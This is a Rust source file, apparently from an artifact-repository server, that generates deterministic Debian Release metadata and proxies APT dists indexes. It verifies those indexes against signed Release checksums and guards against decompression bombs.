///   "Cross-binutils for Win32\n\nMinGW-w64 provides a runtime\n\nLast line"
///
/// Example output:
///   "Cross-binutils for Win32\n .\n MinGW-w64 provides a runtime\n .\n Last line"
fn format_deb822_description(desc: &str) -> String {
    let normalized = normalize_newlines(desc);
    let mut out = String::with_capacity(normalized.len());
    let mut lines = normalized.lines();
    if let Some(first) = lines.next() {
        out.push_str(first.trim());
    }
    for line in lines {
        out.push('\n');
        let trimmed = line.trim();
        if trimmed.is_empty() {
            out.push_str(" .");
        } else {
            out.push(' ');
            out.push_str(trimmed);
        }
    }
    out
}

/// Read per-repository APT release metadata overrides from
/// `repository_config`. `apt_origin` and `apt_label` fall back to
/// defaults (`DEFAULT_APT_ORIGIN` / `DEFAULT_APT_LABEL`) when unset.
/// `apt_release_version` and `apt_description` are returned as
/// `Option<String>` — `None` when unset or empty, meaning the caller
/// omits those lines from the Release file.
///
/// Errors propagate for the same reason they do in `release_publish_timestamp`:
/// these values are rendered into the signed document, so falling back to the
/// defaults on a transient DB fault would flip `Origin:`/`Label:` between the
/// `Release` and `Release.gpg` renders and break the detached signature.
async fn fetch_apt_release_metadata(
    db: &PgPool,
    repo_id: uuid::Uuid,
) -> Result<(String, String, Option<String>, Option<String>), Response> {
    let rows: Vec<(String, Option<String>)> = sqlx::query_as(
        "SELECT key, value FROM repository_config \
         WHERE repository_id = $1 \
           AND key IN ('apt_origin', 'apt_label', 'apt_release_version', 'apt_description')",
    )
    .bind(repo_id)
    .fetch_all(db)
    .await
    .map_err(crate::api::handlers::db_err)?;

    let mut origin: Option<String> = None;
    let mut label: Option<String> = None;
    let mut release_version: Option<String> = None;
    let mut description: Option<String> = None;

    for (key, value) in &rows {
        let raw = value.as_deref().unwrap_or("");
        let trimmed = raw.trim();
        if trimmed.is_empty() {
            continue;
        }
        match key.as_str() {
            "apt_origin" | "apt_label" | "apt_release_version" => {
                let single_line = take_first_line(trimmed);
                if contains_newline(trimmed) {
                    tracing::warn!(
                        repo_id = %repo_id,
                        key = %key,
                        "{} is multi-line; only the first line will be used",
                        key
                    );
                }
                match key.as_str() {
                    "apt_origin" => origin = Some(single_line),
                    "apt_label" => label = Some(single_line),
                    "apt_release_version" => release_version = Some(single_line),
                    _ => unreachable!(),
                }
            }
            "apt_description" => {
                if contains_newline(trimmed) {
                    tracing::warn!(
                        repo_id = %repo_id,
                        "apt_description is multi-line; will be formatted per deb822"
                    );
                }
                description = Some(trimmed.to_string());
            }
            _ => {}
        }
    }

    Ok((
        origin.unwrap_or_else(|| DEFAULT_APT_ORIGIN.to_string()),
        label.unwrap_or_else(|| DEFAULT_APT_LABEL.to_string()),
        release_version,
        description,
    ))
}

/// Return the first line of `s` (up to but not including the first
/// newline of any style).
fn take_first_line(s: &str) -> String {
    // Normalize \r\n and bare \r to \n so `.lines()` splits correctly.
    let normalized = normalize_newlines(s);
    normalized
        .lines()
        .next()
        .unwrap_or(&normalized)
        .trim()
        .to_string()
}

/// Resolve the `Date:` stamped into a generated `Release`.
///
/// This MUST be a pure function of repository state and MUST NOT read the wall
/// clock. `Release` and `Release.gpg` are rendered by two *independent*
/// requests, and the detached signature only verifies if both renders produce
/// byte-identical documents. A `Utc::now()` here made the document depend on
/// the second in which each request happened to land, so an untampered repo
/// served a `Release` whose bytes differed from the bytes `Release.gpg` had
/// signed whenever the two fetches straddled a second boundary — `apt-secure`
/// then reports `BAD signature` on an honest repo.
///
/// The publish timestamp is the newest mutation of the repository's artifacts
/// (`created_at`/`updated_at`, deleted rows included), falling back to the
/// repository's own `created_at` for an empty repo. It is identical for every
/// reader of a given repository state, including separate backend replicas.
///
/// Counting deleted rows is deliberate: it keeps the stamp monotonic. Filtering
/// them out would move `Date:` *backward* when the newest artifact is removed —
/// and apt clients holding a newer cached `Date:` do not reject a backward
/// step, they silently keep the cached metadata and `apt-get update` exits 0
/// with no diagnostics (see `release_date_floor` for the measured mechanism),
/// so the repo would freeze for existing clients with nothing alerting anyone.
/// It does not follow that every content
/// change moves the stamp forward — only writers that stamp `updated_at` do.
/// `ArtifactService::delete_artifact` and the retention/lifecycle sweeps in
/// `lifecycle_service` do (every sweep UPDATE sets `updated_at = NOW()`); the
/// Conan overwrite-supersede path does not, so that deletion changes the index
/// without advancing `Date:`. That is a fidelity gap
/// in what `Date:` reports, not a signature hazard: both renders of a given
/// state still agree, which is the invariant this function exists to hold.
///
/// The state stamp is floored at [`release_date_floor`] (the binary's build
/// timestamp). Without the floor, deploying the state-derived `Date:` would
/// step it *backward* exactly once on every pre-existing repo — from the last
/// `Utc::now()` a pre-fix build served to the last repo mutation — and every
/// apt client that had already cached the newer value would silently pin to
/// its pre-deploy metadata (see [`release_date_floor`]).
///
/// Errors propagate. A failed read here must fail the request, not fall back to
/// a default: `Release` and `Release.gpg` are separate requests, so a transient
/// DB fault on one of them would otherwise stamp a different `Date:` than the
/// other and produce a detached signature over bytes the client never received
/// — reintroducing the `BAD signature` this function exists to prevent, and
/// doing so under load, exactly when the inter-request gap is widest.
async fn release_publish_timestamp(
    db: &PgPool,
    repo_id: uuid::Uuid,
    source_repo_ids: &[uuid::Uuid],
) -> Result<chrono::DateTime<chrono::Utc>, Response> {
    // A Virtual's index is built from its members, so their artifacts and the
    // moment each joined move its `Date:` too
    let stamp: Option<(Option<chrono::DateTime<chrono::Utc>>,)> = sqlx::query_as(
        r#"
        SELECT GREATEST(
                 (SELECT MAX(GREATEST(a.created_at, a.updated_at))
                    FROM artifacts a
                   WHERE a.repository_id = ANY($2)),
                 (SELECT MAX(r.created_at) FROM repositories r WHERE r.id = ANY($2)),
                 (SELECT MAX(m.created_at) FROM virtual_repo_members m
                   WHERE m.virtual_repo_id = $1),
                 (SELECT r.created_at FROM repositories r WHERE r.id = $1)
               )
        "#,
    )
    .bind(repo_id)
    .bind(source_repo_ids)
    .fetch_optional(db)
    .await
    .map_err(crate::api::handlers::db_err)?;

    // `repositories.created_at` is NOT NULL and the row was resolved earlier in
    // this request, so a NULL here means the repository was deleted mid-render.
    // Fail rather than stamp a placeholder: a placeholder would differ from the
    // sibling request that still saw the repo.
    stamp
        .and_then(|(t,)| t)
        .map(|t| t.max(release_date_floor()))
        .ok_or_else(|| {
            (
                StatusCode::NOT_FOUND,
                "Repository no longer exists".to_string(),
            )
                .into_response()
        })
}

/// Monotonic floor for the `Release` `Date:` field: the moment this binary was
/// built (`ak_build_info::RELEASE_DATE_FLOOR_EPOCH`, baked by that crate's
/// build script; honors `SOURCE_DATE_EPOCH` so reproducible builds stay
/// reproducible, and is a fixed 2026-01-01 in dev and test builds so they do
/// not depend on the clock).
///
/// Why a floor exists: [`release_publish_timestamp`] replaced a `Utc::now()`
/// stamp with a state-derived one, so at deploy every pre-existing repo steps
/// `Date:` backward exactly once — from "the last time a client fetched
/// `Release`" to "the last time anything changed", potentially months on a
/// quiescent repo. apt does not reject a backward `Date:` and does not warn:
/// `pkgAcqMetaBase::VerifyVendor` (apt-pkg/acquire-item.cc; verified identical
/// in apt 2.2.4, 2.6.1 and 2.8.3, detached `Release`+`Release.gpg` and
/// `InRelease` alike) converts it into a fake If-Modified-Since hit, discards
/// the downloaded metadata, keeps the client's cached set, and `apt-get
/// update` exits 0 with zero diagnostics. No configuration option controls
/// that path (`Acquire::Check-Date=false` does not unlock it — that option
/// governs the separate *future*-Date check). Every existing client would
/// therefore silently freeze on pre-deploy metadata until `Date:` climbs past
/// its cached value — indefinitely on a quiescent repo. Flooring the stamp at
/// the build timestamp keeps the first post-deploy render at least as new as
/// any wall-clock `Date:` the previous build served before this build existed.
///
/// Why the *build* timestamp specifically: the floor must be (a) at least the
/// last `Utc::now()` a pre-fix build served, (b) identical across replicas —
/// every replica runs the same image, so a compile-time constant is — and
/// (c) stable across process restarts. A process-start time fails (b) and (c):
/// replicas start at different moments, so the same repository state would
/// render different bytes on different replicas and the detached-signature
/// invariant this file exists to hold would break again.
fn release_date_floor() -> chrono::DateTime<chrono::Utc> {
    // Compile-time constant; degrade to "no floor" (epoch 0) rather than
    // panic inside a request handler should it ever be out of range.
    chrono::DateTime::from_timestamp(ak_build_info::RELEASE_DATE_FLOOR_EPOCH, 0)
        .unwrap_or(chrono::DateTime::<chrono::Utc>::UNIX_EPOCH)
}

/// Render the `Date:` field value. Split out so the exact wire format is
/// pinned by a unit test.
fn format_release_date(published_at: chrono::DateTime<chrono::Utc>) -> String {
    published_at.format("%a, %d %b %Y %H:%M:%S UTC").to_string()
}

/// Everything the `Release` document is rendered from. Constructing this is the
/// only place repository state is read; `render_release_document` is then a
/// pure function of it, so the same repository state always renders the same
/// bytes no matter which request (or which replica) does the rendering.
struct ReleaseRenderInput<'a> {
    origin: &'a str,
    label: &'a str,
    distribution: &'a str,
    version: Option<&'a str>,
    description: Option<&'a str>,
    published_at: chrono::DateTime<chrono::Utc>,
    architectures: &'a str,
    components: &'a str,
    /// `(path, bytes)` for every index file the hash sections cover.
    files: &'a [(String, Vec<u8>)],
}

/// Render the Debian `Release` document. Pure: identical input renders
/// byte-identical output, which is what makes the detached `Release.gpg`
/// signature verify against the separately-rendered `Release`.
fn render_release_document(input: &ReleaseRenderInput<'_>) -> String {
    let mut release = String::new();
    release.push_str(&format!("Origin: {}\n", input.origin));
    release.push_str(&format!("Label: {}\n", input.label));
    release.push_str(&format!("Suite: {}\n", input.distribution));
    release.push_str(&format!("Codename: {}\n", input.distribution));
    if let Some(ver) = input.version {
        release.push_str(&format!("Version: {}\n", ver));
    }
    if let Some(desc) = input.description {
        release.push_str("Description: ");
        release.push_str(&format_deb822_description(desc));
        release.push('\n');
    }
    release.push_str(&format!(
        "Date: {}\n",
        format_release_date(input.published_at)
    ));
    release.push_str(&format!("Architectures: {}\n", input.architectures));
    release.push_str(&format!("Components: {}\n", input.components));
    push_release_hash_section(&mut release, "MD5Sum", input.files, |bytes| {
        ArtifactService::calculate_md5(bytes)
    });
    push_release_hash_section(&mut release, "SHA1", input.files, |bytes| {
        ArtifactService::calculate_sha1(bytes)
    });
    push_release_hash_section(&mut release, "SHA256", input.files, |bytes| {
        ArtifactService::calculate_sha256(bytes)
    });
    release
}

async fn generate_release_content(
    state: &SharedState,
    repo_id: uuid::Uuid,
    source_repo_ids: &[uuid::Uuid],
    distribution: &str,
) -> Result<String, Response> {
    let (components, architectures) = discover_release_layout(&state.db, source_repo_ids).await?;
    let component_str = components.iter().cloned().collect::<Vec<_>>().join(" ");
    let arch_str = architectures.iter().cloned().collect::<Vec<_>>().join(" ");

    let mut release_files = Vec::new();
    for component in &components {
        for arch in &architectures {
            let entries =
                fetch_package_entries(&state.db, source_repo_ids, component, arch).await?;
            let packages_text = build_packages_text(&entries);
            let packages_bytes = packages_text.into_bytes();
            let packages_path = format!("{}/binary-{}/Packages", component, arch);
            release_files.push((packages_path, packages_bytes.clone()));

            let gz_bytes = gzip_compress(&packages_bytes).map_err(|e| {
                (
                    StatusCode::INTERNAL_SERVER_ERROR,
                    format!("Compression error: {}", e),
                )
                    .into_response()
            })?;
            release_files.push((
                format!("{}/binary-{}/Packages.gz", component, arch),
                gz_bytes,
            ));

            let xz_bytes = xz_compress(&packages_bytes).map_err(|e| {
                (
                    StatusCode::INTERNAL_SERVER_ERROR,
                    format!("XZ compression error: {}", e),
                )
                    .into_response()
            })?;
            release_files.push((
                format!("{}/binary-{}/Packages.xz", component, arch),
                xz_bytes,
            ));
        }
    }

    // Derived from repository state, never from the wall clock: see
    // `release_publish_timestamp`. Both reads propagate their errors so a
    // transient DB fault fails this request instead of silently rendering a
    // document that differs from the sibling `Release`/`Release.gpg` render.
    let published_at = release_publish_timestamp(&state.db, repo_id, source_repo_ids).await?;

    let (origin, label, version, description) =
        fetch_apt_release_metadata(&state.db, repo_id).await?;

    Ok(render_release_document(&ReleaseRenderInput {
        origin: &origin,
        label: &label,
        distribution,
        version: version.as_deref(),
        description: description.as_deref(),
        published_at,
        architectures: &arch_str,
        components: &component_str,
        files: &release_files,
    }))
}

async fn discover_release_layout(
    db: &PgPool,
    repo_ids: &[uuid::Uuid],
) -> Result<(BTreeSet<String>, BTreeSet<String>), Response> {
    let artifacts: Vec<(String, Option<serde_json::Value>)> = sqlx::query_as(
        r#"
        SELECT a.path, am.metadata
        FROM artifacts a
        LEFT JOIN artifact_metadata am ON am.artifact_id = a.id
        WHERE a.repository_id = ANY($1)
          AND a.is_deleted = false
          AND a.path LIKE 'pool/%'
        "#,
    )
    .bind(repo_ids)
    .fetch_all(db)
    .await
    .map_err(crate::api::handlers::db_err)?;

    let mut components = BTreeSet::new();
    let mut architectures = BTreeSet::new();

    for artifact in &artifacts {
        let (path, metadata) = artifact;
        if let Some(component) = metadata
            .as_ref()
            .and_then(|m| json_string(m, "component"))
            .map(str::to_string)
            .or_else(|| component_from_pool_path(path).map(str::to_string))
        {
            components.insert(component);
        }

        if let Some(filename) = path.rsplit('/').next() {
            if let Some(info) = parse_deb_filename(filename) {
                let control = control_from_metadata_or_filename(metadata.as_ref(), &info);
                architectures.insert(control.architecture);
            }
        }
    }

    if components.is_empty() {
        components.insert("main".to_string());
    }

    if architectures.is_empty() {
        architectures.insert("all".to_string());
        architectures.insert("amd64".to_string());
        architectures.insert("arm64".to_string());
    }

    Ok((components, architectures))
}

fn component_from_pool_path(path: &str) -> Option<&str> {
    let rest = path.strip_prefix("pool/")?;
    rest.split('/')
        .next()
        .filter(|component| !component.is_empty())
}

fn gzip_compress(data: &[u8]) -> Result<Vec<u8>, io::Error> {
    let mut encoder = GzBuilder::new()
        .mtime(0)
        .write(Vec::new(), Compression::default());
    encoder.write_all(data)?;
    encoder.finish()
}

fn push_release_hash_section<F>(
    release: &mut String,
    section: &str,
    files: &[(String, Vec<u8>)],
    hash: F,
) where
    F: Fn(&[u8]) -> String,
{
    release.push_str(section);
    release.push_str(":\n");
    for (path, bytes) in files {
        release.push_str(&format!(" {} {} {}\n", hash(bytes), bytes.len(), path));
    }
}

// ---------------------------------------------------------------------------
// GET /debian/{repo_key}/dists/{distribution}/Release
// ---------------------------------------------------------------------------

/// Handles resolving a Debian repo and proxying dists metadata from
/// upstream for remote repos. Captures the per-request context so each
/// handler only needs to call `proxy.dists("suffix", "ct").await?`.
struct DebianProxy<'a> {
    state: &'a SharedState,
    /// The CALLER (#3323). A Virtual repo's dists metadata is served from its
    /// members, each a separate repository with its own ACL, so the member walk
    /// must be narrowed to the ones this caller may read directly.
    auth: Option<&'a AuthExtension>,
    repo_key: &'a str,
    distribution: &'a str,
}

impl<'a> DebianProxy<'a> {
    async fn resolve(
        state: &'a SharedState,
        auth: Option<&'a AuthExtension>,
        repo_key: &'a str,
        distribution: &'a str,
    ) -> Result<(Self, RepoInfo), Response> {
        let repo = resolve_debian_repo(&state.db, repo_key).await?;
        Ok((
            Self {
                state,
                auth,
                repo_key,
                distribution,
            },
            repo,
        ))
    }

    async fn dists(
        &self,
        suffix: &str,
        content_type: &'static str,
        repo: &RepoInfo,
    ) -> Result<(), Response> {
        // Virtual repos: try each Remote member in priority order so a
        // virtual APT repo can serve dists metadata when its top-level
        // type is `virtual` (#1147). Local/Staging members produce
        // their dists metadata locally, handled by the caller's
        // post-`dists()` fallthrough, so we only need to handle Remote.
        if repo.repo_type == RepositoryType::Virtual {
            let upstream_path = format!("dists/{}/{}", self.distribution, suffix);
            if let Some(resp) = try_virtual_dists(
                self.state,
                self.auth,
                repo.id,
                self.repo_key,
                self.distribution,
                &upstream_path,
                content_type,
            )
            .await?
            {
                return Err(resp);
            }
            return Ok(());
        }

        if repo.repo_type != RepositoryType::Remote {
            return Ok(());
        }
        let (upstream_url, proxy) = match (&repo.upstream_url, &self.state.proxy_service) {
            (Some(u), Some(p)) => (u, p),
            _ => return Ok(()),
        };
        let upstream_path = format!("dists/{}/{}", self.distribution, suffix);

        // Epoch-based lazy invalidation: if the cached file is older
        // than the release epoch, invalidate it so the streaming fetch
        // treats it as a cache miss and re-fetches from upstream.
        maybe_invalidate_by_epoch(proxy, self.repo_key, self.distribution, &upstream_path).await;

        // Use a Debian-format repo so the cache TTL classifier sees the
        // real format: by-hash paths classify as Immutable (10-year TTL),
        // while ordinary dists/ index files stay Mutable (5-min TTL).
        // The generic proxy_fetch_capped helper defaults to Generic,
        // which treats every path as mutable.
        let proxy_repo = proxy_helpers::build_remote_repo_with_format(
            repo.id,
            self.repo_key,
            upstream_url,
            RepositoryFormat::Debian,
        );
        // #2684: reserve against the process-wide buffered-metadata byte budget
        // BEFORE buffering the upstream/cached index. Debian must keep buffering
        // (the index is verified byte-for-byte against the signed `Release`, so
        // it cannot stream), but the buffer participates in the same shared
        // bound as every other proxy-metadata format, so N concurrent index
        // fetches can never drive resident memory past the budget. The permit is
        // held for the whole fetch + signed-Release verification below.
        let _budget_permit = proxy_helpers::proxy_metadata_budget()
            .reserve(proxy_helpers::LARGE_METADATA_MAX_BYTES)
            .await;
        let (content, upstream_ct) = proxy
            .fetch_artifact_capped(
                &proxy_repo,
                &upstream_path,
                proxy_helpers::LARGE_METADATA_MAX_BYTES,
            )
            .await
            .map_err(map_proxy_err)?;
        // #2459 Tier A: reject an index the signed Release does not vouch for.
        enforce_dists_integrity(
            proxy,
            repo.id,
            self.repo_key,
            upstream_url,
            self.distribution,
            &upstream_path,
            suffix,
            &content,
        )
        .await?;
        Err(build_dists_response(content, upstream_ct, content_type))
    }

    /// Variant of `dists` that uses TTL + conditional-request +
    /// epoch-based lazy invalidation for Release/InRelease files.
    ///
    /// Sibling files compare their own `cached_at` against the release
    /// epoch timestamp to decide freshness at read time.
    ///
    /// Used by the Release / InRelease handlers.
    async fn dists_detecting_change(
        &self,
        suffix: &str,
        content_type: &'static str,
        repo: &RepoInfo,
    ) -> Result<(), Response> {
        let upstream_path = format!("dists/{}/{}", self.distribution, suffix);

        // Virtual: iterate Remote members.
        if repo.repo_type == RepositoryType::Virtual {
            if let Some(resp) = try_virtual_dists_detecting_change(
                self.state,
                self.auth,
                repo.id,
                self.repo_key,
                self.distribution,
                &upstream_path,
                content_type,
            )
            .await?
            {
                return Err(resp);
            }
            return Ok(());
        }

        if repo.repo_type != RepositoryType::Remote {
            return Ok(());
        }
        let (upstream_url, proxy) = match (&repo.upstream_url, &self.state.proxy_service) {
            (Some(u), Some(p)) => (u, p),
            _ => return Ok(()),
        };

        let pseudo_repo = proxy_helpers::build_remote_repo(repo.id, self.repo_key, upstream_url);
        // #2684: bound the buffered Release/InRelease document against the shared
        // proxy-metadata byte budget (see `dists`), held across the revalidation
        // fetch and the signed-release cache update below.
        let _budget_permit = proxy_helpers::proxy_metadata_budget()
            .reserve(proxy_helpers::LARGE_METADATA_MAX_BYTES)
            .await;
        let (content, upstream_ct, changed) = proxy
            .fetch_dists_with_revalidation(
                &pseudo_repo,
                &upstream_path,
                self.distribution,
                DEFAULT_DISTS_INDEX_TTL_SECS,
            )
            .await
            .map_err(map_proxy_err)?;

        if changed {
            // Drop any signed-Release entries for this dist; the next
            // InRelease / Release.gpg fetch will re-sign against the new
            // content (#1236).
            signed_release_cache_invalidate(self.state, self.repo_key, self.distribution).await;
        }

        Err(build_dists_response(content, upstream_ct, content_type))
    }
}

/// Pure helper that builds the HTTP response for a successful dists
/// fetch (either through the direct-Remote path or after a Virtual
/// member match). Extracted so the Content-Type fallback and length
/// header construction can be exercised without async runtime or DB.
fn build_dists_response(
    content: Bytes,
    upstream_ct: Option<String>,
    default_content_type: &str,
) -> Response {
    Response::builder()
        .status(StatusCode::OK)
        .header(
            CONTENT_TYPE,
            upstream_ct.unwrap_or_else(|| default_content_type.to_string()),
        )
        .header(CONTENT_LENGTH, content.len().to_string())
        .body(Body::from(content))
        .unwrap()
}

/// Pure helper that decides whether a Remote member should be tried
/// for the current dists request. Returns the upstream URL when the
/// member is eligible, `None` otherwise. Extracted so the
/// member-filter predicate is unit-testable without DB access.
fn remote_member_upstream(member: &crate::models::repository::Repository) -> Option<&str> {
    if member.repo_type != RepositoryType::Remote {
        return None;
    }
    member.upstream_url.as_deref()
}

// ---------------------------------------------------------------------------
// Remote-proxy integrity verification (#2459)
//
// Tier A (mandatory): every dists index proxied from a Remote upstream is
// checked against the checksum table of the repo's signed Release/InRelease
// before it is served or persisted. A mismatch means the upstream (or a MITM)
// answered a signed-Release-covered path with content the signature does not
// vouch for, so the fetch is rejected with 502 and the poisoned cache entry
// is evicted.
//
// Tier B (best-effort): a pool `.deb` download is gated on the SHA-256 the
// cached Packages index records for its `Filename`, so a mismatching body is
// still streamed to the client (which verifies it itself) but never written
// to the proxy cache. Both tiers apply to `repo_type == Remote` only.
// ---------------------------------------------------------------------------

/// Outcome of checking a proxied dists index against the signed Release.
#[derive(Debug, PartialEq, Eq)]
enum IndexVerification {
    /// The path is covered by the signed Release (or is a by-hash path) and
    /// the fetched content matched.
    Verified,
    /// The signed Release does not cover this path; nothing to enforce.
    NotCovered,
    /// The content did not match the signed Release entry (or by-hash digest).
    Mismatch,
}

/// If `path` is a `by-hash/SHA256/<hex>` index variant, return the embedded
/// digest. Such paths are content-addressed, so the digest in the path is the
/// integrity claim apt selected from the (already-verified) signed Release.
fn by_hash_sha256(path: &str) -> Option<&str> {
    let idx = path.find("by-hash/SHA256/")?;
    let tail = &path[idx + "by-hash/SHA256/".len()..];
    let hex = tail.split('/').next()?;
    if hex.is_empty() {
        None
    } else {
        Some(hex)
    }
}

/// Verify a fetched dists index (`dist_relative_path`, relative to
/// `dists/{distribution}/`) against the signed Release checksum table. Pure so
/// the match / sha-mismatch / size-mismatch / by-hash / not-covered branches
/// are unit-testable without a runtime or storage.
fn verify_index_against_release(
    release_checksums: &HashMap<String, (String, u64)>,
    dist_relative_path: &str,
    content: &[u8],
) -> IndexVerification {
    let actual_sha = hex::encode(Sha256::digest(content));
    let actual_size = content.len() as u64;

    if let Some(expected) = by_hash_sha256(dist_relative_path) {
        return if actual_sha.eq_ignore_ascii_case(expected) {
            IndexVerification::Verified
        } else {
            IndexVerification::Mismatch
        };
    }

    match release_checksums.get(dist_relative_path) {
        Some((sha, size)) => {
            if actual_sha.eq_ignore_ascii_case(sha) && actual_size == *size {
                IndexVerification::Verified
            } else {
                IndexVerification::Mismatch
            }
        }
        None => IndexVerification::NotCovered,
    }
}

/// Load and parse the SHA256 checksum table from the repo's signed Release,
/// preferring `InRelease` and falling back to `Release`. Best-effort: returns
/// `None` when neither can be loaded or neither carries a SHA256 section (in
/// which case the caller serves the fetch unchanged, mirroring apt, which
/// itself refuses unsigned indices downstream).
async fn load_release_checksums(
    proxy: &ProxyService,
    repo_id: uuid::Uuid,
    repo_key: &str,
    upstream_url: &str,
    distribution: &str,
) -> Option<HashMap<String, (String, u64)>> {
    load_release_checksums_at(
        proxy,
        repo_id,
        repo_key,
        upstream_url,
        &format!("dists/{distribution}"),
        distribution,
    )
    .await
}

/// [`load_release_checksums`] for a release document in `release_dir`
/// (`dists/<suite>` for the suite layout, the suite directory of a flat
/// repository, #4619), revalidated under `epoch_distribution`'s release epoch.
async fn load_release_checksums_at(
    proxy: &ProxyService,
    repo_id: uuid::Uuid,
    repo_key: &str,
    upstream_url: &str,
    release_dir: &str,
    epoch_distribution: &str,
) -> Option<HashMap<String, (String, u64)>> {
    let pseudo_repo = proxy_helpers::build_remote_repo(repo_id, repo_key, upstream_url);
    for name in ["InRelease", "Release"] {
        let path = flat_release_path(release_dir, name);
        if let Ok((bytes, _ct, _changed)) = proxy
            .fetch_dists_with_revalidation(
                &pseudo_repo,
                &path,
                epoch_distribution,
                DEFAULT_DISTS_INDEX_TTL_SECS,
            )
            .await
        {
            let text = String::from_utf8_lossy(&bytes);
            let table = crate::formats::debian::parse_release_checksums(&text);
            if !table.is_empty() {
                return Some(table);
            }
        }
    }
    None
}

/// Tier A guard: verify a freshly-proxied dists index against the signed
/// Release and, on a checksum/size mismatch, evict the just-written cache
/// entry and return a 502. `dist_relative_path` is the tail of `upstream_path`
/// beneath `dists/{distribution}/`.
#[allow(clippy::too_many_arguments)]
async fn enforce_dists_integrity(
    proxy: &ProxyService,
    repo_id: uuid::Uuid,
    repo_key: &str,
    upstream_url: &str,
    distribution: &str,
    upstream_path: &str,
    dist_relative_path: &str,
    content: &[u8],
) -> Result<(), Response> {
    let Some(table) =
        load_release_checksums(proxy, repo_id, repo_key, upstream_url, distribution).await
    else {
        return Ok(());
    };
    reject_unverified_index(
        proxy,
        repo_key,
        upstream_path,
        &table,
        dist_relative_path,
        content,
    )
    .await
}

/// Shared Tier A verdict: on a checksum/size mismatch against the signed
/// `Release` table, evict the cached `upstream_path` and answer 502.
async fn reject_unverified_index(
    proxy: &ProxyService,
    repo_key: &str,
    upstream_path: &str,
    table: &HashMap<String, (String, u64)>,
    release_relative_path: &str,
    content: &[u8],
) -> Result<(), Response> {
    if verify_index_against_release(table, release_relative_path, content)
        == IndexVerification::Mismatch
    {
        // Evict the poisoned entry so a later read cannot serve it.
        let _ = proxy.invalidate_cache_by_key(repo_key, upstream_path).await;
        return Err((
            StatusCode::BAD_GATEWAY,
            "Upstream index failed integrity verification against the signed Release",
        )
            .into_response());
    }
    Ok(())
}

/// Resolve the expected SHA-256 for a pool artifact from a parsed Packages
/// `Filename` -> (sha, size) map. The Packages `Filename` field carries the
/// full pool-relative path, so a direct lookup suffices. Pure (map lookup).
fn resolve_pool_deb_checksum(
    packages: &HashMap<String, (String, u64)>,
    artifact_path: &str,
) -> Option<String> {
    packages.get(artifact_path).map(|(sha, _)| sha.clone())
}

/// True when `cache_path` names a cached Packages index for `component` and
/// `arch` (any distribution / compression). Pure so the shape match is
/// unit-testable. Used to narrow the cached-index scan at pool download time.
fn is_matching_packages_index(cache_path: &str, component: &str, arch: &str) -> bool {
    if !cache_path.starts_with("dists/") {
        return false;
    }
    let needle = format!("/{}/binary-{}/Packages", component, arch);
    if !cache_path.contains(&needle) {
        return false;
    }
    let leaf = cache_path.rsplit('/').next().unwrap_or("");
    matches!(leaf, "Packages" | "Packages.gz" | "Packages.xz")
}

/// Ceiling on the *decompressed* size of a cached Packages index we will
/// expand while resolving a pool `.deb`'s expected checksum (#2459 Tier B DoS
/// guard). A signed Release can vouch for a small compressed index that passes
/// Tier A (checksum + size ≤ the metadata cap) yet expands unbounded (>100x →
/// multi-GiB) — capping the decode bounds worst-case memory. A stream that
/// would exceed this is treated as "unresolvable" (returns `None`) so the pool
/// download falls back to the Content-Length-gated cache commit; Tier B is
/// best-effort and must never hard-fail the download.
const MAX_DECOMPRESSED_INDEX_BYTES: u64 = 128 * 1024 * 1024;

/// Skip decompressing a cached *compressed* index whose body is already this
/// large. A legitimately-published Packages index compresses far smaller
/// (tens of MiB for the largest suites), so this bounds the work before the
/// decoder even starts and cheaply rejects an oversized bomb payload.
const MAX_COMPRESSED_INDEX_BYTES: usize = 32 * 1024 * 1024;

/// Decompress a cached Packages index body into text based on the cache
/// path's extension (`.gz` / `.xz` / plain). Returns `None` on a decode error
/// or when the input would exceed the decompression-bomb caps
/// ([`MAX_COMPRESSED_INDEX_BYTES`] / [`MAX_DECOMPRESSED_INDEX_BYTES`]).
fn decompress_packages_index(cache_path: &str, bytes: &[u8]) -> Option<String> {
    let compressed = cache_path.ends_with(".gz") || cache_path.ends_with(".xz");
    if compressed && bytes.len() > MAX_COMPRESSED_INDEX_BYTES {
        return None;
    }
    if cache_path.ends_with(".gz") {
        read_index_capped(GzDecoder::new(bytes))
    } else if cache_path.ends_with(".xz") {
        // Multi-stream: Ubuntu's release pockets publish two concatenated streams.
        read_index_capped(XzDecoder::new_multi_decoder(bytes))
    } else {
        Some(String::from_utf8_lossy(bytes).into_owned())
    }
}

/// Read a decoder to completion, bounded at [`MAX_DECOMPRESSED_INDEX_BYTES`].
/// Returns `None` on a decode error OR when the decompressed stream would
/// exceed the cap (a decompression bomb), so the caller treats the index as
/// unresolvable rather than expanding it into memory unbounded.
fn read_index_capped<R: Read>(reader: R) -> Option<String> {
    // Read one byte past the cap so a stream that exactly fills it but carries
    // more data is still detected as over-limit.
    let mut buf = Vec::new();
    reader
        .take(MAX_DECOMPRESSED_INDEX_BYTES + 1)
        .read_to_end(&mut buf)
        .ok()?;
    if buf.len() as u64 > MAX_DECOMPRESSED_INDEX_BYTES {
        return None;
    }
    String::from_utf8(buf).ok()
}

/// Entries kept across all parsed tables: about ten Debian `main` indexes, or
/// roughly 140 MiB.
const PARSED_PACKAGES_MAX_ENTRIES: u64 = 600_000;

const PARSED_PACKAGES_IDLE: std::time::Duration = std::time::Duration::from_secs(6 * 3600);

fn parsed_packages_cache() -> &'static crate::formats::debian::ParsedPackagesCache {
    static CACHE: std::sync::OnceLock<crate::formats::debian::ParsedPackagesCache> =
        std::sync::OnceLock::new();
    CACHE.get_or_init(|| {
        crate::formats::debian::ParsedPackagesCache::new(
            PARSED_PACKAGES_MAX_ENTRIES,
            PARSED_PACKAGES_IDLE,
        )
    })
}

/// The table of a cached Packages index, decoded as `name` says and parsed
/// only if `digest`, the SHA-256 of `bytes`, is not in the cache. `Ok(None)`
/// when the index cannot be decoded; `Err` only when the decode slots are
/// saturated (#2561).
async fn parsed_packages_index(
    digest: &str,
    name: &str,
    bytes: &[u8],
) -> crate::error::Result<Option<std::sync::Arc<crate::formats::debian::PackagesTable>>> {
    parsed_packages_cache()
        .get_or_load(digest, name, || async {
            // #2561: permit-scoped decode on the serve path (each cached index
            // inflates up to the 128 MiB budget); on saturation it waits
            // briefly for a slot, then sheds 503 (#6230). The permit is
            // released before the next cache read.
            let text = crate::util::bounded_archive::with_ingest_extraction_waiting(|| {
                decompress_packages_index(name, bytes)
            })
            .await?;
            Ok(text.map(|text| crate::formats::debian::parse_packages_index(&text)))
        })
        .await
}

/// Tier B resolver: find the SHA-256 the cached Packages index records for a
/// pool artifact, so the streamed `.deb` download can gate its cache commit on
